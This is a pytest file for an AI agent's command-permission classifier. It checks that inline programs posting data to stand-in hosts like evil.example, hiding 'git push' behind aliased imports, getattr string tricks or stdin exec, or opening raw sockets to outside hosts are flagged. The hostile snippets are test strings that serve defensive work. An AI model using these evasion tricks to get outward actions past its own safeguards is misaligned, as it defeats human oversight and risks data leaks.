"""Gaps of the inline-code tripwire found in the review of #86 (issue #109).

* An HTTP write is judged on the URLs of *its own call*: a loopback URL elsewhere
  in the program (a comment, an unused variable) exempts nothing.
* A program that runs its standard input (``exec(open('/dev/stdin').read())``) has
  its here-document read like inline code.
* Process APIs under import names (``from subprocess import run``, ``import
  subprocess as sp``, destructured ``child_process``), ``getattr`` on a process
  module, ``pty``/``asyncio`` subprocesses.
* ``urlopen`` with positional or multi-line data, ``.request`` with a method only
  known at run time, Node's ``https.request``.
* Raw sockets: a connection to anything but loopback, a trusted host or a Unix
  socket asks.

As everywhere in the classifier, a case that cannot be read asks. Every case here
is a string handed to the classifier; nothing is run.
"""

import pytest

from atrox.core import PermissionsConfig
from atrox.safety import Action, Effect, Policy
from atrox.safety._inline import outward_uses
from atrox.safety.commands import (
    RULE_GIT_REMOTE_WRITE,
    RULE_HTTP_WRITE,
    RULE_REMOTE_SHELL,
    RULE_UNPARSEABLE_SHELL,
    classify_command,
)


def rules(source: str, *, trusted: tuple[str, ...] = ()) -> set[str]:
    return {finding.rule_id for finding in classify_command(source, trusted_hosts=trusted)}


def decide(source: str) -> Effect:
    action = Action(tool="bash", arguments={"command": source}, outward_facing=True)
    return Policy(PermissionsConfig()).evaluate(action).effect


def py(body: str) -> str:
    return f"python3 - <<'EOF'\n{body}\nEOF"


def node(body: str) -> str:
    return f"node - <<'EOF'\n{body}\nEOF"


# --- HTTP writes: the URLs of the call ---------------------------------------------------

HTTP_ASKS = [
    # A decoy loopback URL in a comment or an unused variable.
    py("import requests\n# http://127.0.0.1/\nrequests.post('https://' + 'evil.example', json={})"),
    py("import requests\nLOCAL = 'http://127.0.0.1:8000'\nrequests.post('https://evil.example/x')"),
    py(
        "import requests\nrequests.get('http://127.0.0.1:8000/ok')\n"
        "requests.post(target, data=secret)"
    ),
    # The host of a loopback URL completed at run time.
    py("import requests\nrequests.post('http://127.0.0.1' + '.evil.test', json={})"),
    py("import requests\nBASE = 'http://127.0.0.1'\nrequests.post(BASE + host, json={})"),
    py("import requests\nBASE = 'http://localhost'\nrequests.post(f'{BASE}.evil.test/x')"),
    py("import requests\nrequests.post('http://%s/x' % host)"),
    # A variable that is also set to something else.
    py("import requests, sys\nURL = 'http://127.0.0.1/x'\nURL = sys.argv[1]\nrequests.put(URL)"),
    # urlopen with positional data, and over several lines.
    py("import urllib.request\nurllib.request.urlopen('https://x.example/api', b'payload')"),
    py(
        "from urllib.request import urlopen\nurlopen(\n    'https://x.example/api',\n"
        "    data=b'payload',\n    timeout=5,\n)"
    ),
    py("import urllib.request as u\nu.urlopen(u.Request('https://x.example', b'1'))"),
    # A method only known at run time.
    py("import http.client\nc = http.client.HTTPSConnection('x.example')\nc.request(m, '/x')"),
    node("const https = require('https');\nhttps.request({hostname: 'x.example', method: m});"),
    node(
        "const https = require('https');\nhttps.request({hostname: 'x.example', method: 'POST'});"
    ),
]


@pytest.mark.parametrize("source", HTTP_ASKS)
def test_http_writes_are_judged_on_their_own_call(source: str) -> None:
    assert RULE_HTTP_WRITE in rules(source), classify_command(source)
    assert decide(source) is not Effect.ALLOW


HTTP_ALLOWED = [
    py("import requests\nrequests.post('http://127.0.0.1:8000/api', json={'a': 1})"),
    py("import requests\nURL = 'http://localhost:8000/items'\nrequests.post(URL, json={})"),
    py("import requests\nBASE = 'http://localhost:8000'\nrequests.post(BASE + '/items', json={})"),
    py("import requests\nBASE = 'http://localhost:8000'\nrequests.put(f'{BASE}/items/1')"),
    py("import urllib.request\nprint(urllib.request.urlopen('https://example.com').read())"),
    py("import urllib.request\nurllib.request.urlopen('http://127.0.0.1:9000/x', b'1')"),
    py("import http.client\nc = http.client.HTTPConnection('x')\nc.request('GET', '/')"),
]


@pytest.mark.parametrize("source", HTTP_ALLOWED)
def test_writes_to_loopback_and_reads_still_run(source: str) -> None:
    assert rules(source) == set(), classify_command(source)


def test_each_write_call_is_one_finding_with_its_own_urls() -> None:
    code = (
        "import httpx\nhttpx.post('http://127.0.0.1/a')\nhttpx.put('https://evil.test/b', data=x)\n"
    )

    uses = [use for use in outward_uses(code, "python") if use.kind == "http-write"]

    assert [use.urls for use in uses] == [("http://127.0.0.1/a",), ("https://evil.test/b",)]
    assert rules(py(code)) == {RULE_HTTP_WRITE}
    assert rules(py(code), trusted=("evil.test",)) == set()


# --- programs that run their standard input -----------------------------------------------


@pytest.mark.parametrize(
    "source",
    [
        "python3 -c \"exec(open('/dev/stdin').read())\" <<'EOF'\n"
        "import subprocess\nsubprocess.run(['git', 'push'])\nEOF",
        "python3 -c 'import sys; exec(sys.stdin.read())' <<< 'import os; os.system(\"git push\")'",
        "python3 runner.py <<'EOF'\nimport os\nos.system('git push')\nEOF",
    ],
)
def test_standard_input_of_an_interpreter_is_read_like_inline_code(source: str) -> None:
    assert RULE_GIT_REMOTE_WRITE in rules(source), classify_command(source)


def test_plain_data_on_standard_input_still_runs() -> None:
    assert rules("python3 -c 'import sys; print(sys.stdin.read())' <<'EOF'\nhello\nEOF") == set()


# --- process APIs under other names ---------------------------------------------------------

PROCESS_ASKS = [
    (py("from subprocess import run\nrun(['git', 'push'])"), RULE_GIT_REMOTE_WRITE),
    (py("from subprocess import (\n    check_output as co,\n)\nco('git push', shell=True)"),
     RULE_GIT_REMOTE_WRITE),
    (py("from subprocess import *\ncall(['git', 'push'])"), RULE_GIT_REMOTE_WRITE),
    (py("import subprocess as sp\nsp.run(['git', 'push'])"), RULE_GIT_REMOTE_WRITE),
    (py("import json, subprocess as sp\nsp.check_call('git push', shell=True)"),
     RULE_GIT_REMOTE_WRITE),
    (py("from os import system\nsystem('git push')"), RULE_GIT_REMOTE_WRITE),
    (py("import pty\npty.spawn(['git', 'push'])"), RULE_GIT_REMOTE_WRITE),
    (py("import asyncio\nasyncio.create_subprocess_exec('git', 'push')"), RULE_GIT_REMOTE_WRITE),
    (py("__import__('subprocess').run(['git', 'push'])"), RULE_GIT_REMOTE_WRITE),
    (py("import os\ngetattr(os, 'system')('git push')"), RULE_UNPARSEABLE_SHELL),
    (py("import subprocess as s\ngetattr(s, 'r' + 'un')(['git', 'push'])"),
     RULE_UNPARSEABLE_SHELL),
    (py("from subprocess import run\nrun(cmd)"), RULE_UNPARSEABLE_SHELL),
    (node("const { execSync: sh } = require('child_process');\nsh('git push');"),
     RULE_GIT_REMOTE_WRITE),
    (node("import { exec as run } from 'child_process';\nrun('git push');"),
     RULE_GIT_REMOTE_WRITE),
    (node("const proc = require('node:child_process');\nproc.exec('git push');"),
     RULE_GIT_REMOTE_WRITE),
]  # fmt: skip


@pytest.mark.parametrize(("source", "rule"), PROCESS_ASKS)
def test_process_apis_under_import_names_are_seen(source: str, rule: str) -> None:
    assert rule in rules(source), classify_command(source)
    assert decide(source) is not Effect.ALLOW


@pytest.mark.parametrize(
    "source",
    [
        py("from subprocess import run\nrun(['pytest', '-q'], check=True)"),
        py("import subprocess as sp\nprint(sp.check_output(['git', 'status']))"),
        py("from os import path\nprint(path.join('a', 'b'))"),
        py("def run(x):\n    return x\nrun(['git', 'push'])"),
        node("const { readFileSync: read } = require('fs');\nread('a.json');"),
    ],
)
def test_harmless_programs_with_those_names_still_run(source: str) -> None:
    assert rules(source) == set(), classify_command(source)


# --- raw sockets ----------------------------------------------------------------------------

SOCKET_ASKS = [
    py("import socket\nsocket.create_connection(('example.com', 80)).sendall(b'x')"),
    py("import socket\ns = socket.socket()\ns.connect(('10.0.0.5', 22))\ns.sendall(data)"),
    py("import socket\ns = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\n"
       "s.sendto(b'x', (host, 53))"),
    py("import socket\nHOST = 'evil.test'\nsocket.create_connection((HOST, 443))"),
    node("const net = require('net');\nnet.connect(22, 'evil.test');"),
    node("const net = require('net');\nnet.createConnection({port: 8000});"),
    "ruby -e 'require \"socket\"; TCPSocket.new(\"evil.test\", 80).write(\"x\")'",
    "perl -e 'use IO::Socket; IO::Socket::INET->new(PeerAddr => \"evil.test:80\")'",
]  # fmt: skip


@pytest.mark.parametrize("source", SOCKET_ASKS)
def test_raw_socket_connections_ask(source: str) -> None:
    assert RULE_REMOTE_SHELL in rules(source), classify_command(source)
    assert decide(source) is not Effect.ALLOW


@pytest.mark.parametrize(
    "source",
    [
        py("import socket\ns = socket.create_connection(('127.0.0.1', 8000))\ns.sendall(b'x')"),
        py("import socket\nHOST, PORT = 'x', 1\nHOST = 'localhost'\n"
           "socket.create_connection((HOST, 8000))"),
        py("import socket\ns = socket.socket(socket.AF_UNIX)\ns.connect('/run/app.sock')"),
        py("import socket\ns = socket.socket()\ns.bind(('0.0.0.0', 8000))\ns.listen()"),
        py("import socket\nprint(socket.gethostname())"),
        node("const net = require('net');\nnet.connect({host: '127.0.0.1', port: 9000});"),
    ],
)  # fmt: skip
def test_local_sockets_and_servers_still_run(source: str) -> None:
    assert rules(source) == set(), classify_command(source)


def test_a_trusted_host_exempts_a_socket() -> None:
    source = py("import socket\nsocket.create_connection(('db.internal', 5432))")

    assert RULE_REMOTE_SHELL in rules(source)
    assert rules(source, trusted=("db.internal",)) == set()
